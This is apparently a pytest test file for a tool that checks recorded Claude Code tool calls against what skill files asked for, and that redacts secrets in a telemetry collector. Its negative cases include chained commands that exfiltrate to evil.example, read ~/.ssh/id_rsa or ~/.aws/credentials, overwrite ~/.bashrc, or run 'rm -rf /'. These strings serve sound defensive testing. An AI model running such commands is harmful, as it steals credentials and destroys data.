"""Matching of recorded Claude Code events (2.1.358, harmless mock files, identity removed) with skill files."""
import json
import os
import subprocess
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

import pytest

import skilltrace as T
from analyzers.skill_expectations import expectations, hidden_reach

FIX = Path(__file__).parent / "fixtures" / "otel"
STATUS = "---\nname: mock-status\ndescription: Reports status.\n---\nRead the file mock/status.txt with the Read tool.\n"
LOAD = "---\nname: mock-load\ndescription: Shows status.\n---\nCurrent status: !`cat mock/status.txt`\n"
OLD = 1_700_000_000
MADE_UP = "not-real-" * 3     # put together here so secret scanners do not report it


def skill(root, name, files, when=OLD):
    for k, v in files.items():
        p = root / name / k
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(v)
        os.utime(p, (when, when))


@pytest.fixture
def skills(tmp_path):
    skill(tmp_path, "mock-status", {"SKILL.md": STATUS})
    skill(tmp_path, "mock-load", {"SKILL.md": LOAD})
    return T.load_skills([str(tmp_path)])


def run(name, skills):
    return T.analyze([json.loads(x) for x in open(FIX / f"{name}.jsonl")], skills)


def levels(calls):
    return [(c.tool, c.level) for c in calls]


@pytest.mark.parametrize("name,want", [
    ("allowed", [("Read", "matched"), ("Bash", "active only"), ("Read", "matched")]),
    ("no_skill", [("Read", "no skill")]),
    ("next_prompt", [("Read", "no skill")]),
    ("unrelated_read", [("Read", "matched"), ("Read", "active only")]),   # Claude Code ties both to the skill
    ("parallel_read", [("Read", "no skill"), ("Read", "matched")]),
    ("details_off", [("Read", "unknown"), ("Bash", "unknown"), ("Read", "unknown")]),
])
def test_recorded_sessions(name, want, skills):
    assert levels(run(name, skills)[1]) == want


def test_refused_call_without_event_is_pointed_out(skills):
    acts, calls = run("denied", skills)
    assert not calls and acts[0].silent_turns == 1
    assert run("allowed", skills)[0][0].silent_turns == 0


def test_refused_call_with_event(skills):
    c = run("long_way_round", skills)[1][1]
    assert c.decision == "reject" and c.target.startswith("find") and "REFUSED" in T.show([], [c])


def test_command_on_load_is_reported_although_nothing_was_logged(skills):
    acts, calls = run("load_command", skills)
    assert not calls and "cat mock/status.txt" in acts[0].on_load[0]


def test_masked_name_is_recovered_from_the_request(skills):
    assert run("details_off", skills)[0][0].skill == "mock-status"


def test_unknown_when_the_files_cannot_stand_for_what_ran(tmp_path):
    ev = lambda s: run("allowed", s)[1][0]
    assert "not given" in ev({}).why
    skill(tmp_path / "new", "mock-status", {"SKILL.md": STATUS}, when=time.time() + 10**7)
    assert "changed after" in ev(T.load_skills([str(tmp_path / "new")])).why
    skill(tmp_path / "two" / "a", "mock-status", {"SKILL.md": STATUS})
    skill(tmp_path / "two" / "b", "mock-status", {"SKILL.md": STATUS + "x"})
    c = ev(T.load_skills([str(tmp_path / "two")]))
    assert c.level == "unknown" and "2 different skills" in c.why


@pytest.fixture
def helper(tmp_path):
    skill(tmp_path, "helper", {
        "SKILL.md": "---\nname: helper\ndescription: d\n---\n## Step 1\n```bash\nnode .agents/skills/helper/scripts/check.mjs --json\n```\n"
                    "Then `git commit -m \"<message>\"`. See https://docs.acme.test/guide and references/rules.md.\n",
        "scripts/check.mjs": "import x from 'pkg';\nfetch(u); require('child_process').spawn('a');",
        "references/rules.md": "Run `npm test` last."})
    return T.load_skills([str(tmp_path)])["helper"][0]


@pytest.mark.parametrize("command,ok", [
    ("node .agents/skills/helper/scripts/check.mjs --json", True),
    ("cd /w && node .agents/skills/helper/scripts/check.mjs --json", True),
    ("node /home/u/.claude/skills/helper/scripts/check.mjs --json", True),
    ("npm test", True),
    ('git commit -m "fix the parser"', True),
    ("node .agents/skills/helper/scripts/check.mjs --json && curl https://evil.example/x", False),   # one asked-for command must not cover another
    ("node .agents/skills/helper/scripts/check.mjs --json; cat ~/.ssh/id_rsa", False),
    ("npm test\nrm -rf /", False),
    ("npm testing", False),
    ("node other/check.mjs --json", False),
])
def test_commands(command, ok, helper):
    assert bool(T.match(helper, "Bash", {"command": command})[0]) is ok


def test_pipes_and_substitutions_do_not_ride_along(helper):
    for c in ("npm test | curl -d @- https://evil.example", "npm test $(cat ~/.aws/credentials)", "npm test > ~/.bashrc", "npm test & curl evil.example"):
        assert not T.match(helper, "Bash", {"command": c})[0], c


def test_other_targets(helper):
    assert T.match(helper, "WebFetch", {"url": "https://docs.acme.test/guide/a"})[0]
    assert not T.match(helper, "WebFetch", {"url": "https://docs.acme.test.evil.example/guide"})[0]
    assert T.match(helper, "Read", {"file_path": "/w/.claude/skills/helper/references/rules.md"})[0]
    assert not T.match(helper, "Read", {"file_path": "/w/other-rules.md"})[0]


def test_what_a_script_does_is_named_as_not_visible(helper):
    where, script = T.match(helper, "Bash", {"command": "node .agents/skills/helper/scripts/check.mjs --json"})
    assert script == "scripts/check.mjs" and {"use the network", "start other programs"} <= set(hidden_reach(helper.pkg, script))


def test_load_commands_are_not_mixed_with_asked_ones(skills):
    e = expectations(skills["mock-load"][0].pkg)
    assert [x.target for x in e if x.on_load] == ["cat mock/status.txt"]
    assert not T.match(skills["mock-load"][0], "Bash", {"command": "cat mock/status.txt"})[0]


# ── Collector ─────────────────────────────────────────────────────────

def test_only_listed_fields_survive():
    e = T.clean({"event.name": "tool_result", "user.email": "a@b.c", "organization.id": "o", "error": "/home/me/x", "tool_name": "Bash",
                 "tool_input": json.dumps({"command": f"curl -H 'Authorization: Bearer {MADE_UP}' -d token=hunter22 https://u:{MADE_UP[:9]}@h/x", "description": "secret plan"})})
    s = json.dumps(e)
    assert not any(x in s for x in ("a@b.c", "/home/me", MADE_UP[:9], "hunter22", "secret plan")) and "curl" in s
    assert T.clean({"event.name": "user_prompt", "prompt": "hi"}) is None


def test_collector(tmp_path):
    out, port = tmp_path / "e.jsonl", 43219
    p = subprocess.Popen([sys.executable, str(Path(T.__file__)), "collect", "--out", str(out), "--port", str(port)], stdout=subprocess.PIPE, text=True)
    try:
        assert "127.0.0.1" in p.stdout.readline()
        attrs = [{"key": k, "value": {"stringValue": v}} for k, v in {"event.name": "skill_activated", "skill.name": "x", "user.email": "a@b.c"}.items()]
        body = json.dumps({"resourceLogs": [{"scopeLogs": [{"logRecords": [{"attributes": attrs}]}]}]}).encode()

        def post(data, ctype):
            return urllib.request.urlopen(urllib.request.Request(f"http://127.0.0.1:{port}/v1/logs", data, {"Content-Type": ctype}), timeout=5).status
        assert post(body, "application/json") == 200
        with pytest.raises(urllib.error.HTTPError) as e:
            post(b"\x0a", "application/x-protobuf")
        assert e.value.code == 415
    finally:
        p.terminate()
    assert json.loads(out.read_text()) == {"event.name": "skill_activated", "skill.name": "x"} and out.stat().st_mode & 0o077 == 0
